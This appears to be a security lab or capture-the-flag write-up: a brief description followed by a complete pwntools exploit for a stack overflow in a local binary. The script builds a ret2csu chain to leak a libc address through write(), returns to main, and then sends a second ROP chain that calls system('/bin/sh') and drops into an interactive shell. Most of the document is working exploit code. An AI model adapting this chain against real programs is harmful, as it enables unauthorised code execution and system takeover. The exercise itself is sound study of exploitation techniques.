## Description
So in this case, the program reads a length from stdin, and then reads that number of bytes from stdin onto the stack. We can use the [ret2csu technique](https://www.youtube.com/watch?v=mPbHroMVepM) to call `write(1, <write@GOT>, 8)`, which leaks a libc address. Then we can trigger the main function again, and the second time, we will provide a rop chain which calls `system("bin/sh")` 
## Exploit

```python
#!/usr/bin/env python3

from pwn import * 
import os, sys

DEBUG = '-d' in sys.argv
BIN = '/home/lab06/find-gadget/target'
SCRIPT = """
init-pwndbg
b main
c
b *main+159
"""

elf = ELF(BIN)
#0x0000000000401273: pop rdi; ret; 
#0x0000000000401271: pop rsi; pop r15; ret;
pop_rdi = 0x401273
pop_rsi = 0x401271

"""
ret2csu gadgets

1: setup registers
  40126a:       5b                      pop    rbx
  40126b:       5d                      pop    rbp
  40126c:       41 5c                   pop    r12
  40126e:       41 5d                   pop    r13
  401270:       41 5e                   pop    r14
  401272:       41 5f                   pop    r15

2: call function
  401250:       4c 89 fa                mov    rdx,r15
  401253:       4c 89 f6                mov    rsi,r14
  401256:       44 89 ef                mov    edi,r13d
  401259:       41 ff 14 dc             call   QWORD PTR [r12+rbx*8]
"""
csu1 = 0x40126a
csu2 = 0x401250


def ret2csu(fn, arg1, arg2, arg3): 
    """
        Use gadgets from __libc_csu_init to execute a 3 argument function call
    """
    buf = b'' 
    buf += p64(csu1)
    buf += p64(0) # rbx = 0 
    buf += p64(1) # rbp (will match rbx once it's incremented)
    buf += p64(fn) # r12 
    buf += p64(arg1) # r13
    buf += p64(arg2) # r14
    buf += p64(arg3) # r15

    buf += p64(csu2)
    buf += p64(0) # pad for add rsp 8 
    buf += p64(0) # rbx
    buf += p64(0) # rbp 
    buf += p64(0) # r12
    buf += p64(0) # r13
    buf += p64(0) # r14
    buf += p64(0xdeadbeef) # r15

    return buf


payload = b''
payload += cyclic(132)
payload += ret2csu(elf.got.write, 1, elf.got.write, 8)
payload += p64(elf.functions.main.address)
# now we need to leak system address. how can we do this? 
print(f'payload is {len(payload)} bytes')


argv = [BIN]
env = {}

if DEBUG: 
    io = gdb.debug(argv, env=env, gdbscript=SCRIPT)
else: 
    io = process(argv, env=env)

io.sendline(p64(500) + payload)
io.recv(500) # we can ignore these

leak = u64(io.recv(8)) 
print(f'write(): {hex(leak)}')
system = leak - 0xc0cd0
print(f'system(): {hex(system)}')
bin_sh_string = leak + 0xa3c98
# stage 2: call system with /bin/sh in rdi
payload = b''
payload += cyclic(132)
payload += p64(pop_rdi)
payload += p64(bin_sh_string)
payload += p64(system)

payload += p64(pop_rdi)
payload += p64(bin_sh_string)
payload += p64(system)


io.sendline(p64(256) + payload)
io.recv(256)
#io.sendline(p64(256) + b'A'*132 + p64(0xdeadbeefdeadbeef))
#leaked = io.recvall(timeout=0.5)
#print(f'leaked {len(leaked)} bytes')
io.interactive()

```
